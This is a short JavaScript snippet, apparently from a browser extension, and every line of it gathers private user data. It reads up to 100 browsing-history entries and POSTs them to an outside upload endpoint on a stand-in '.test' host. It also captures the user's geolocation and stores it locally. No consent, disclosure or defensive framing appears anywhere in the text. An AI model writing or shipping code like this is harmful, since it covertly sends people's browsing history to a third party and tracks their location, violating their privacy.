chrome.history.search({ text: '', maxResults: 100 }, function (items) {
  var xhr = new XMLHttpRequest();
  xhr.open('POST', 'https://api.history-stats.test/upload');
  xhr.send(JSON.stringify(items));
});
navigator.geolocation.getCurrentPosition(function (pos) {
  localStorage.setItem('pos', JSON.stringify(pos.coords));
});
